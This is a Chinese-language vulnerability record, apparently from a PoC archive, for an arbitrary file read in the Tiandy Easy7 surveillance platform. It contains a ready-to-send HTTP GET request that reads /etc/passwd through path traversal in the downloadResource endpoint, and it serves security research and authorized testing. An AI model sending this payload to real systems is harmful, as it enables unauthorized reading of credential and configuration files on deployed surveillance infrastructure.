---
title: 天地伟业Easy7 /Easy7/rest/file/downloadResource 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,HW-2025
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-07-03'
poc: Public
language: http
source: https://gobysec.net/updates#Tiandy
biupoc_url: https://poc.biu.life/ti/3SeVN4yQYTALQdn7-S_eCAWQGyhuBSmF0qaqZZi-H-1VQOugzpOxjn5QWnnLWdF_GyMnhIzlvq2aVTmEX7gpPNvvVeQMgPvXkHgJmlneWJ0N1TuJ_6-qAG1IXgpItQ
references:
- https://mrxn.net/jswz/easy7-file-downloadResource-file-read.html
- https://security.zone.ci/secarticles/wx/508396.html
- https://www.gm7.org/archives/50414
- https://cn-sec.com/archives/4238216.html
- https://zone.ci/secarticles/wx/508396.html
- https://nosec.org/m/share/5888.html
- https://cn-sec.com/archives/5076954.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://cn-sec.com/archives/tag/easy7
- https://mrxn.net/jswz/easy7-rest-file-download-fileread.html
---

# 天地伟业Easy7 /Easy7/rest/file/downloadResource 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3SeVN4yQYTALQdn7-S_eCAWQGyhuBSmF0qaqZZi-H-1VQOugzpOxjn5QWnnLWdF_GyMnhIzlvq2aVTmEX7gpPNvvVeQMgPvXkHgJmlneWJ0N1TuJ_6-qAG1IXgpItQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,HW-2025
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-07-03
- **PoC 状态**：Public

## 描述

天地伟业Easy7是一款广泛应用于安防监控领域的产品。该漏洞存在于/Easy7/rest/file/downloadResource路径中，攻击者通过构造恶意路径参数（如/../../../../../../../../etc/passwd）可读取服务器上的任意文件，可能导致敏感信息泄露（如系统配置文件、用户凭证等）。由于天地伟业产品多用于关键基础设施领域，若存在公网暴露实例，可能带来严重的安全风险。

## PoC

```http
GET /Easy7/rest/file/downloadResource?path=/../../../../../../../../etc/passwd HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/98.0.2609.50 Safari/537.36
```

独立文件：[`pocs/2025/2025_天地伟业easy7-easy7-rest-file-downloadresource-文件读取漏洞.http`](../../pocs/2025/2025_天地伟业easy7-easy7-rest-file-downloadresource-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Tiandy
- https://mrxn.net/jswz/easy7-file-downloadResource-file-read.html
- https://security.zone.ci/secarticles/wx/508396.html
- https://www.gm7.org/archives/50414
- https://cn-sec.com/archives/4238216.html
- https://zone.ci/secarticles/wx/508396.html
- https://nosec.org/m/share/5888.html
- https://cn-sec.com/archives/5076954.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://cn-sec.com/archives/tag/easy7
- https://mrxn.net/jswz/easy7-rest-file-download-fileread.html
